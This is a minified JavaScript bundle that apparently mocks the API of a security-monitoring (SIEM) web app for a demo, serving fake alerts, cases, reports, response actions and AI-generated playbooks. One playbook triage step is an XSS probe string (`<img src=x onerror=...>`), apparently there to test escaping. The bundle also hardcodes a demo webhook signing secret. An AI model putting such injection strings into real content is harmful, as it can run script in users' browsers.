i=Dl(e,t);return[{ruleId:r.ruleId,title:s(n,{ruleId:r.ruleId,title:r.ruleTitle}),level:El(t),alerts:t.length,matches:t.reduce((e,{count:t})=>e+t,0),kept:i.length,firstSeen:t.map(({firstSeen:e})=>e).toSorted()[0]??r.firstSeen,lastSeen:t.map(({lastSeen:e})=>e).toSorted().at(-1)??r.lastSeen,hosts:[...new Set(t.flatMap(({host:e})=>e??[]))],techniques:[...new Set(t.flatMap(({techniques:e})=>e))],tactics:[...new Set(t.flatMap(({tactics:e})=>e))],author:r.author,url:r.ruleUrl,license:r.license,explained:await Cl(r.ruleId,n),events:i.filter((e,t)=>t<2||t===i.length-1)}]})),l=new Map;for(let t of i)for(let n of Wa(e,t).about){let e=`${n.kind} ${n.name}`;l.set(e,{...n,alerts:(l.get(e)?.alerts??0)+1})}let u=e=>[...l.values()].filter(t=>t.kind===e);return{at:new Date().toISOString(),case:r.case,alerts:i,entries:a,detections:c.flat(),moreRules:Math.max(o.length-20,0),involved:{items:Ct.flatMap(e=>u(e).toSorted((e,t)=>t.alerts-e.alerts).slice(0,12).map(({name:t,importance:n,owner:r,address:i,alerts:a})=>({kind:e,name:t,importance:n,owner:r,address:i,alerts:a}))),more:{host:0,user:0,address:0},countries:i.map(t=>Wa(e,t).countries).find(Boolean)??null,threats:ka(u(`address`).map(({name:e})=>e))},evidence:await kl(Dl(e,i))}}var jl=()=>({informational:0,low:0,medium:0,high:0,critical:0}),Ml=e=>{let t=jl();for(let{level:n}of e)t[n]+=1;return t},Nl=e=>Math.round(Date.parse(`${e}T00:00:00Z`)/Sl/7);function Pl(e,t){let n=Nl(t);return e.alerts.flatMap((e,t)=>(t*7+n*3)%5<2?[]:[{alert:e,day:(t*5+n)%7}])}async function Fl(e,t,n,r){let i=Date.now(),a=Date.parse(`${t}T00:00:00Z`)+new Date().getTimezoneOffset()*6e4,o=a+7*Sl,c=Pl(e,t).filter(({day:e})=>a+e*Sl<=i),l=c.map(({alert:e})=>e),u=i>=o,d=e=>!u||e%9==4,f=e=>[`false_positive`,`benign`,`true_positive`][e%3],p=e=>l.filter((t,n)=>!d(n)&&f(n)===e).length,m=wl(l),h=Eo(e).toSorted((e,t)=>e.level===t.level?t.number-e.number:0),ee=$s().filter(({status:e})=>e===`silent`),te=Eo(e).filter(({state:e})=>e===`open`),re=Vc().filter(({state:e})=>e===`active`);return{at:new Date(i).toISOString(),week:t,timeZone:n,from:new Date(a).toISOString(),to:new Date(o).toISOString(),alerts:{byLevel:Ml(l),before:Ml(Pl(e,ne(t,-7)).map(({alert:e})=>e)),byDay:[0,1,2,3,4,5,6].map(e=>({day:ne(t,e),byLevel:Ml(c.filter(t=>t.day===e).map(({alert:e})=>e))})),outcome:{open:l.filter((e,t)=>d(t)).length,openSevere:l.filter(({level:e},t)=>d(t)&&Jt(e)>=4).length,truePositive:p(`true_positive`),falsePositive:p(`false_positive`),benign:p(`benign`)}},cases:{opened:h.length,closed:h.length-te.length,toOpen:1560,toClose:h.length>te.length?6540:null,items:h,total:h.length},rules:await Promise.all(m.slice(0,5).flatMap(e=>{let[t]=e;if(t===void 0)return[];let{ruleId:n,ruleTitle:i,author:a,ruleUrl:o,license:c}=t;return Cl(n,r).then(t=>({ruleId:n,title:s(r,{ruleId:n,title:i}),level:El(e),alerts:e.length,hosts:new Set(e.flatMap(({host:e})=>e??[])).size,falsePositives:Math.floor(e.length/3),author:a,url:o,license:c,explained:t}))})),moreRules:Math.max(m.length-5,0),watched:{hosts:$s().filter(({lastSeenAt:e})=>e!==null).length,events:e.events.length*7},exceptions:{items:re.slice(0,1).map(({id:e,ruleTitle:t,reason:n,createdBy:r,until:i})=>({id:e,rule:t,reason:n,createdBy:r,until:i})),added:Math.min(re.length,1),inForce:re.length},pending:i-o>=7*Sl?null:{unseen:Ml(e.alerts.filter(({status:e})=>e===`new`)),openCases:te.length,casesWithoutOwner:te.filter(({owner:e})=>e===null).length,silentHosts:{items:ee.map(({name:e,lastSeenAt:t})=>({name:e,lastSeenAt:t})),total:ee.length}}}}var Il=()=>T(401,`Unauthorized`,`Sign in to continue`);function Ll(e){return[v.get(`/api/cases/:id/report`,async({params:t,request:n})=>{if(!j())return Il();let r=_.safeParse(t);if(!r.success)return E(r.error);let i=o.safeParse(D(n));if(!i.success)return E(i.error);let a=await Al(e(),r.data.id,i.data.lang);return a?y.json(a):T(404,`Not Found`,`Case not found`)}),v.get(`/api/cases/:id/evidence`,async({params:t})=>{if(!j())return Il();let n=_.safeParse(t);if(!n.success)return E(n.error);let r=e(),i=Do(r,n.data.id);if(i===void 0)return T(404,`Not Found`,`Case not found`);let a=Dl(r,i.alerts),{number:o,id:s}=i.case,c={number:o,...await kl(a)};return L({actor:M(),action:`case.evidence`,target:s,details:c}),new y(Ol(a),{headers:{"Content-Type":`application/x-ndjson; charset=utf-8`,"Content-Disposition":`attachment; filename="${ye(o)}"`}})}),v.get(`/api/reports/week`,async({request:t})=>{if(!j())return Il();let n=Te.safeParse(D(t));if(!n.success)return E(n.error);let{week:r,timeZone:i,lang:a}=n.data;return y.json(await Fl(e(),r,i,a))})]}var Rl=`whsec_QSBrZXkgdGhhdCBvbmx5IHRoZSBkZW1vIGhhcywgMzI=`,zl=36e5,Bl,Vl=null,Hl=()=>Bl??=$a();function Ul(e){Bl=[...Hl().filter(({id:t})=>t!==e.id),e].toSorted((e,t)=>e.name.localeCompare(t.name))}var Wl=()=>T(401,`Unauthorized`,`Sign in to continue`),Gl=e=>T(409,`Conflict`,`The action cannot be so`,[{path:e,message:e}]),Kl=(e,t)=>Hl().some(n=>n.id!==t&&n.name.toLowerCase()===e.toLowerCase()),ql=(e,t,n)=>L({actor:M(),action:e,target:t,details:n});function Jl(e){if(!j())return Wl();let t=_.safeParse(e);return t.success?Hl().find(({id:e})=>e===t.data.id)??T(404,`Not Found`,`Action not found`):E(t.error)}async function Yl(e,{id:t,tasks:n},r){let i=[...new Map(Do(e,t)?.alerts.map(e=>[e.ruleId,e])).values()].toSorted((e,t)=>ae.indexOf(t.level)-ae.indexOf(e.level));return(await Promise.all(i.map(async({ruleId:e,ruleTitle:t,level:i})=>{let a=await xl(e,r);if(a===null)return[];let o=(t,r)=>r.map((r,i)=>({part:t,index:i,text:r,added:n.some(({guide:n,index:r})=>n?.ruleId===e&&n.part===t&&r===i)}));return[{ruleId:e,title:t,level:i,steps:[...o(`triage`,a.triageSteps),...o(`response`,a.responseSteps)]}]}))).flat()}var Xl=(e,t,n)=>({id:oo(),text:e,state:`open`,guide:t,index:n,addedAt:new Date().toISOString(),addedBy:M(),endedAt:null,endedBy:null,note:null});function Zl(e,t){if(t.length===0)return;e.tasks.push(...t);let n=t.slice(0,20).map(({text:e})=>e);V(e,{kind:`tasks`,count:t.length,first:n})}function Ql(e,t){let n=et.safeParse(t),r=e.runs.find(({id:e})=>e===n.data?.runId);return r===void 0?T(404,`Not Found`,`Run not found`):r.state===`waiting`?r:U(`not-waiting`)}function $l(e){let t=jo(e);return[v.get(`/api/cases/:id/guides`,async({params:t,request:n})=>{if(!j())return Wl();let r=_.safeParse(t);if(!r.success)return E(r.error);let i=o.safeParse(D(n));if(!i.success)return E(i.error);let a=To(e(),r.data.id);if(a===void 0)return T(404,`Not Found`,`Case not found`);let s=await Yl(e(),a,i.data.lang);return y.json({items:s})}),v.post(`/api/cases/:id/tasks`,({params:e,request:n})=>t(e,n,{schema:ce,action:`case.task`,needs:`open`},async(e,t,n)=>{if(`text`in t){Zl(e,[Xl(t.text,null,null)]);return}let r=await Yl(n,e,t.lang),i=[];for(let{ruleId:e,part:n,index:a}of t.steps){let t=r.find(t=>t.ruleId===e),o=t?.steps.find(e=>e.part===n&&e.index===a);if(t===void 0||o===void 0)return T(400,`Bad Request`,`Invalid body`,[{path:`steps`,message:`no guide of this case has this step`}]);let{title:s}=t;o.added||i.push(Xl(o.text,{ruleId:e,title:s,part:n},a))}Zl(e,i)})),v.patch(`/api/cases/:id/tasks/:taskId`,({params:e,request:n})=>t(e,n,{schema:g,action:`case.task`,needs:`open`},(t,{state:n,note:r})=>{let i=m.safeParse(e),a=t.tasks.find(({id:e})=>e===i.data?.taskId);if(a===void 0)return T(404,`Not Found`,`Task not found`);(a.state!==n||a.note!==r)&&(a.state=n,a.note=r,a.endedAt=n===`open`?null:new Date().toISOString(),a.endedBy=n===`open`?null:M(),V(t,{kind:`task`,text:a.text,state:n,note:r}))})),v.post(`/api/cases/:id/runs`,({params:e,request:n})=>t(e,n,{schema:Re,action:`action.ask`,needs:`open`},(e,{actionId:t,target:n,reason:r})=>{let i=Hl().find(({id:e,enabled:n})=>e===t&&n);if(i===void 0)return U(`action-off`);let a={kind:i.target,name:n};if(!Qe(i.target,n))return T(400,`Bad Request`,`Invalid body`,[{path:`target`,message:`must be an IP address`}]);if(e.runs.some(e=>e.state===`waiting`&&e.action.id===t&&e.target.name===n))return U(`asked-already`);let{id:o,name:s,description:c,host:l,approvers:u}=i,d=Date.now(),f=oo();e.runs.unshift({id:f,action:{id:o,name:s,description:c,host:l,approvers:u},target:a,reason:r,state:`waiting`,askedAt:new Date(d).toISOString(),askedBy:M(),expiresAt:new Date(d+24*zl).toISOString(),decidedAt:null,decidedBy:null,note:null,endedAt:null,error:null}),V(e,{kind:`asked`,run:f,action:s,target:a,reason:r})})),v.post(`/api/cases/:id/runs/:runId/approve`,({params:e,request:n})=>t(e,n,{schema:Mt,action:`action.approve`,needs:`open`},t=>{let n=Ql(t,e);if(n instanceof Response)return n;let r=Hl().find(({id:e})=>e===n.action.id);if(r===void 0||!r.enabled)return U(`action-off`);if(Date.parse(r.updatedAt)>Date.parse(n.askedAt))return U(`action-changed`);if(n.action.approvers===`other`&&n.askedBy===M())return U(`own-request`);n.state=`sending`,n.decidedAt=new Date().toISOString(),n.decidedBy=M();let{id:i,target:a}=n;V(t,{kind:`approved`,run:i,action:n.action.name,target:a}),r.lastRun={at:n.decidedAt,state:`done`}})),v.post(`/api/cases/:id/runs/:runId/reject`,({params:e,request:n})=>t(e,n,{schema:Mt,action:`action.reject`,needs:`open`},(t,{note:n})=>{let r=Ql(t,e);if(r instanceof Response)return r;Co(t,r,n)})),v.get(`/api/actions`,()=>j()?y.json({items:Hl()}):Wl()),v.post(`/api/actions`,async({request:e})=>{if(!j())return Wl();let t=Ke.safeParse(await O(e));if(!t.success)return E(t.error);let{credentials:n,...r}=t.data;if(Hl().length>=30)return Gl(`too-many`);if(Kl(r.name))return Gl(`name-taken`);let i=new Date().toISOString(),a={...r,id:oo(),enabled:!0,host:new URL(n.url).host,lastRun:null,createdAt:i,updatedAt:i};return Ul(a),ql(`action.create`,a.id,{name:a.name}),y.json({action:a,signingSecret:Rl},{status:201})}),v.patch(`/api/actions/:id`,async({params:e,request:t})=>{let n=Jl(e);if(n instanceof Response)return n;let r=ft.safeParse(await O(t));if(!r.success)return E(r.error);let{credentials:i,...a}=r.data;if(a.name!==void 0&&Kl(a.name,n.id))return Gl(`name-taken`);let o={id:n.id,name:a.name??n.name,description:a.description??n.description,target:a.target??n.target,approvers:a.approvers??n.approvers,enabled:a.enabled??n.enabled,host:i===void 0?n.host:new URL(i.url).host,lastRun:n.lastRun,createdAt:n.createdAt,updatedAt:new Date().toISOString()};return Ul(o),ql(`action.update`,o.id,{name:o.name}),y.json({action:o,signingSecret:null})}),v.delete(`/api/actions/:id`,({params:e})=>{let t=Jl(e);return t instanceof Response?t:(Bl=Hl().filter(({id:e})=>e!==t.id),ql(`action.delete`,t.id,{name:t.name}),new y(null,{status:204}))}),v.post(`/api/actions/:id/test`,({params:e})=>{let t=Jl(e);return t instanceof Response?t:(ql(`action.test`,t.id,{name:t.name}),y.json({ok:Vl===null,error:Vl}))})]}var eu=`<img src=x onerror="alert(1)"> Check the parent process.`,tu={en:{summary:e=>`The rule "${e}" matched. Confirm whether the activity was expected.`,detects:e=>e,matters:`Unexpected activity of this kind often precedes privilege escalation or persistence.`,triage:[`Review the full event and the fields the rule uses.`,eu,`Look for related alerts on the same host within 15 minutes.`],response:[`Confirm with the system owner.`,`Contain the host if the activity is not explained.`],severity:e=>`Level ${e} reflects how specific the rule is.`,noFalsePositives:`Administrative activity.`},es:{summary:e=>`La regla "${e}" coincidió. Confirma si la actividad era esperada.`,detects:()=>`Eventos que coinciden con las condiciones de la regla.`,matters:`Una actividad inesperada de este tipo suele preceder a una escalada de privilegios o a persistencia.`,triage:[`Revisa el evento completo y los campos que usa la regla.`,eu,`Busca alertas relacionadas en el mismo host en 15 minutos.`],response:[`Confirma con el responsable del sistema.`,`Contén el equipo si la actividad no tiene explicación.`],severity:e=>`El nivel ${e} refleja lo específica que es la regla.`,noFalsePositives:`Actividad administrativa.`}};function nu(e,t){if(e.origin!==`sigmahq`||e.path===`rules/sigma/linux/builtin/lnx_buffer_overflows.yml`)return null;let n=tu[t];return{ruleId:e.id,lang:t,playbook:{summary:n.summary(e.title),whatItDetects:n.detects(e.description??e.title),whyItMatters:n.matters,triageSteps:[...n.triage],falsePositives:e.falsepositives.length>0?e.falsepositives:[n.noFalsePositives],responseSteps:[...n.response],severityRationale:n.severity(e.level)},rule:{title:e.title,author:e.author,url:e.url,license:e.license},generated:{tool:`content-pack/1`,model:`a-model`,at:`2026-10-26T02:47:30+00:00`,review:`unreviewed`,notice:`AI-generated content. Review it before relying on it.`},ruleChanged:null}}function ru(e,t){let n=performance.now(),r=t.split(`
`),i=e===`linux_auth`?e=>/^\S+\s+\S+\s+\S+[^:]*:/.test(e):e===`sysmon`||e===`windows_event`||e===`journald`||e===`m365_audit`?e=>e.trimStart().startsWith(`{`):e===`syslog`||e===`fortigate`?e=>/^\s*[<{]/.test(e):e===`mikrotik`?e=>e.trim()!==``:e===`sysmon_linux`?e=>e.includes(`<Event>`):e=>/^\S+ \S+ \S+ \[[^\]]+\] "/.test(e),a=0,o=0,s=[];return r.forEach((t,n)=>{let r=t.replace(/\r$/,``);r.trim()!==``&&(i(r)?a+=1:(o+=1,s.length<20&&s.push({line:n+1,reason:e===`linux_auth`?`not a syslog line`:`not an access log line`})))}),{accepted:a,rejected:o,rejections:s,alertsCreated:0,alertsUpdated:0,durationMs:Math.round((performance.now()-n)*100)/100,pending:0,late:0}}function iu(e){return[Ei,...aa(),...Mo(e),...Ll(e),...$l(e),...rc(),...Pc(e),...Xa(e),...gl(e),...bl(e),...Yc(e),...pa(),...Go(),...Sc(),v.get(`/api/health`,()=>y.json({status:`ok`,db:`ok`,version:`0.1.0-mock`})),...ja(),...Bs(e),v.get(`/api/alerts`,({request:t})=>{let n=at.safeParse(D(t));return n.success?y.json(Ds(e(),n.data)):E(n.error)}),v.get(`/api/alerts/histogram`,({request:t})=>{let n=st.safeParse(D(t));return n.success?y.json(Os(e(),n.data)):E(n.error)}),v.post(`/api/alerts/bulk`,async({request:t})=>{let n=me.safeParse(await O(t));if(!n.success)return E(n.error);let r=new Date().toISOString(),i=0;for(let t of e().alerts)n.data.ids.includes(t.id)&&(Object.assign(t,qt(t,n.data),{updatedAt:r}),i+=1);return y.json({updated:i})}),v.get(`/api/alerts/:id`,({params:t})=>{let n=_.safeParse(t);if(!n.success)return E(n.error);let r=ks(e(),n.data.id);return r?y.json(r):T(404,`Not Found`,`No such alert.`)}),v.patch(`/api/alerts/:id`,async({params:t,request:n})=>{let r=_.safeParse(t);if(!r.success)return E(r.error);let i=a.safeParse(await O(n));if(!i.success)return E(i.error);let o=e().alerts.find(e=>e.id===r.data.id);return o?(Object.assign(o,qt(o,i.data),{updatedAt:new Date().toISOString()}),i.data.note!==void 0&&(o.note=i.data.note),y.json(o)):T(404,`Not Found`,`No such alert.`)}),v.get(`/api/rules`,({request:t})=>{let n=Ce.safeParse(D(t));return n.success?y.json(As(e(),n.data)):E(n.error)}),v.get(`/api/rules/:id`,({params:t})=>{let n=De.safeParse(t);if(!n.success)return E(n.error);let r=e(),i=r.rules.find(e=>e.id===n.data.id);return i?y.json({rule:i,source:r.ruleSources.get(i.id)??``,waiting:ha(i),own:Zc(i.id)}):T(404,`Not Found`,`No such rule.`)}),v.get(`/api/rules/:id/playbook`,({params:t,request:n})=>{let r=De.safeParse(t);if(!r.success)return E(r.error);let i=Se.safeParse(D(n));if(!i.success)return E(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return T(404,`Not Found`,`Rule not found`);let o=nu(a,i.data.lang);return o?y.json(o):T(404,`Not Found`,`No playbook for this rule`)}),v.get(`/api/playbooks/in-short`,({request:t})=>{let n=Ee.safeParse(D(t));if(!n.success)return E(n.error);let r=n.data.rules.flatMap(t=>{let r=e().rules.find(({id:e})=>e===t),i=r&&nu(r,n.data.lang);return i?[{ruleId:t,text:`${i.playbook.summary.split(`. `)[0]}.`}]:[]});return y.json({items:r})}),v.patch(`/api/rules/:id`,async({params:t,request:n})=>{let r=De.safeParse(t);if(!r.success)return E(r.error);let i=te.safeParse(await O(n));if(!i.success)return E(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return T(404,`Not Found`,`No such rule.`);let{enabled:o,level:s}=i.data;if(o!==void 0&&(a.enabled=o),s!==void 0){let e=a.authorLevel??a.level;a.level=s??e,a.level===e?delete a.authorLevel:a.authorLevel=e}return y.json(a)}),v.get(`/api/stats/overview`,({request:t})=>{let n=yt.safeParse(D(t));return n.success?y.json(Ns(e(),n.data)):E(n.error)}),v.get(`/api/attack`,({request:t})=>{let n=le.safeParse(D(t));return n.success?y.json(Ps(e(),n.data)):E(n.error)}),v.get(`/api/coverage`,()=>y.json(va)),v.post(`/api/ingest/upload`,async({request:e})=>{let t=zt.safeParse(D(e));if(!t.success)return E(t.error);if(!(e.headers.get(`content-type`)??``).startsWith(`text/plain`))return T(415,`Unsupported Media Type`,`Send text/plain.`);let n=await e.text();return new TextEncoder().encode(n).length>5242880?T(413,`Payload Too Large`,`The upload limit is 5 MB.`):y.json(ru(t.data.source,n))})]}var au;function ou(){return au??=ei(),au}function su(e){au=e}var cu=iu(ou);function lu(e,{intervalMs:t=45e3,seed:n=7}={}){let r=Sr(n);return n=>{let i=setTimeout(()=>n.onOpen(),0),a=setInterval(()=>{let t=e(),i=x(r,t.alerts.filter(e=>e.level!==`informational`)),a=Date.now(),o=new Date(a).toISOString(),s={...i,id:wr(a,r),status:`new`,resolution:null,note:null,count:1,firstSeen:o,lastSeen:o,matchedAt:o,createdAt:o,updatedAt:o};t.alerts.unshift(s),t.alertEvents.set(s.id,t.alertEvents.get(i.id)??[]),n.onMessage(`alert.created`,JSON.stringify(s))},t);return{close:()=>{clearTimeout(i),clearInterval(a)}}}}var uu=[[`Something is trying every page of web-02`,`Algo está probando todas las páginas de web-02`],[`It is our own scanner, which runs once a month. Next time there will be an exception for its address.`,`Es nuestro propio escáner, que corre una vez al mes. La próxima vez habrá una excepción para su dirección.`],[`Somebody got into bastion-01 as deploy`,`Alguien entró a bastion-01 como deploy`],[`I called whoever uses deploy: it was not them.
The account is closed, its keys are changed, and the disk of the machine is being copied.`,`Llamé a quien usa deploy: no fue él.
La cuenta está cerrada, sus claves están cambiadas y se está copiando el disco del equipo.`],[`The same address is on web-01 now. I am looking at what it left there.`,`La misma dirección está ahora en web-01. Estoy viendo qué dejó ahí.`],[`Change the keys of deploy on every server that has them`,`Cambiar las claves de deploy en todos los servidores que las tienen`],[`It had one on six servers. All of them are new.`,`Tenía una en seis servidores. Todas son nuevas.`],[`Look for the same address in the other servers, a week back`,`Buscar la misma dirección en los otros servidores, una semana atrás`],[`It guessed the password of deploy, and hours later it came back through the web.`,`Adivinó la contraseña de deploy, y horas después volvió por la web.`],[`Block an address`,`Bloquear una dirección`],[`The firewall drops what comes from it for a day, and then lets it in again.`,`El firewall descarta lo que viene de ella por un día, y después la deja entrar otra vez.`],[`Disable a user`,`Cerrar la cuenta de un usuario`],[`Closes the account in the directory and ends its sessions. Undo it there.`,`Cierra la cuenta en el directorio y termina sus sesiones. Se deshace ahí.`],[`Security channel`,`Canal de seguridad`],[`On call`,`De guardia`],[`IT manager`,`Jefa de sistemas`],[`Asked the intern team lead to confirm.`,`Le pedí a quien está a cargo de los practicantes que lo confirme.`],[`Password typo during maintenance.`,`Contraseña mal escrita durante el mantenimiento.`],[`Internal QA test of the search template.`,`Prueba interna de calidad de la plantilla de búsqueda.`],[`Blocked 192.0.2.66 at the firewall.`,`Se bloqueó 192.0.2.66 en el firewall.`],[`Quarterly internal vulnerability scan.`,`Escaneo interno de vulnerabilidades de cada trimestre.`],[`Vulnerability scanner of the office: it runs every Monday.`,`Escáner de vulnerabilidades de la oficina: corre cada lunes.`],[`Practice of systems administration, until the term ends.`,`Prácticas de administración de sistemas, hasta que acabe el ciclo.`],[`The databases are being moved.`,`Mudanza de las bases de datos.`],[`Customers and sales`,`Clientes y ventas`],[`Systems`,`Sistemas`],[`Standby database`,`Base de datos de respaldo`],[`Comes and goes`,`Va y viene`],[`Bots that try passwords`,`Bots que prueban contraseñas`],[`Scanner`,`Escáner`],[`List of last year`,`Lista del año pasado`],[`From a forum`,`De un foro`],[`Failed sign-ins`,`Inicios de sesión fallidos`],[`Web errors without the health check`,`Errores web sin la comprobación de estado`],[`Contractor`,`Contratista`],[`Office laptop`,`Laptop de la oficina`]],du={en:new Map(uu.map(([e,t])=>[t,e])),es:new Map(uu)};function fu(e,t){return typeof t==`string`?du[e].get(t)??t:Array.isArray(t)?t.map(t=>fu(e,t)):typeof t!=`object`||!t?t:Object.fromEntries(Object.entries(t).map(([t,n])=>[t,fu(e,n)]))}var pu={today:2400,before:2300},mu=e=>v.get(`${Et}/rules/:id/playbook`,async({params:t,request:n})=>{let{lang:r}=Se.parse(D(n)),i=()=>T(404,`Not Found`,`No playbook for this rule`),a=ou().rules.find(({id:e})=>e===t.id);if(!a)return i();let o=await e(`/ambar-siem/playbooks/${a.id}.json`);if(!o.ok)return i();let{playbooks:s,generated:c}=await o.json(),{id:l,title:u,author:d,url:f,license:p}=a,m={ruleId:l,lang:r,playbook:s[r],rule:{title:u,author:d,url:f,license:p},generated:c,ruleChanged:null};return y.json(m)}),hu=e=>v.get(`${Et}/playbooks/in-short`,async({request:t})=>{let{lang:n,rules:r}=Ee.parse(D(t)),i=await e(`/ambar-siem/playbooks/in-short.json`),a=i.ok?await i.json():{},o=r.flatMap(e=>{let t=a[e]?.[n];return t===void 0?[]:[{ruleId:e,text:t}]});return y.json({items:o})});function gu(e){let t=e.target instanceof Element?e.target.closest(`a[download]`):null;t instanceof HTMLAnchorElement&&t.pathname.startsWith(`/api/`)&&(e.preventDefault(),window.fetch(t.href).then(async e=>{let n=/filename="([^"]+)"/.exec(e.headers.get(`content-disposition`)??``)?.[1],r=e.headers.get(`content-type`)??void 0;e.ok&&Xt(n??t.download,await e.text(),r)}))}async function _u(e){if(!/^application\/json\b/.test(e.headers.get(`content-type`)??``))return e;let{lang:t}=document.documentElement,n=fu(Gt(t)?t:Kt(),await e.json()),{status:r,headers:i}=e;return new Response(JSON.stringify(n),{status:r,headers:i})}function vu(){su(ei({ordinary:pu})),_i();let e=window.fetch.bind(window),t=[mu(e),hu(e),...cu];return window.fetch=async(n,r)=>{let i=new Request(n,r);if(!new URL(i.url).pathname.startsWith(`/api/`))return e(i);let a=await Ut(t,i);return a?_u(a):new Response(null,{status:404})},document.addEventListener(`click`,gu),lu(ou)}export{vu as startDemo};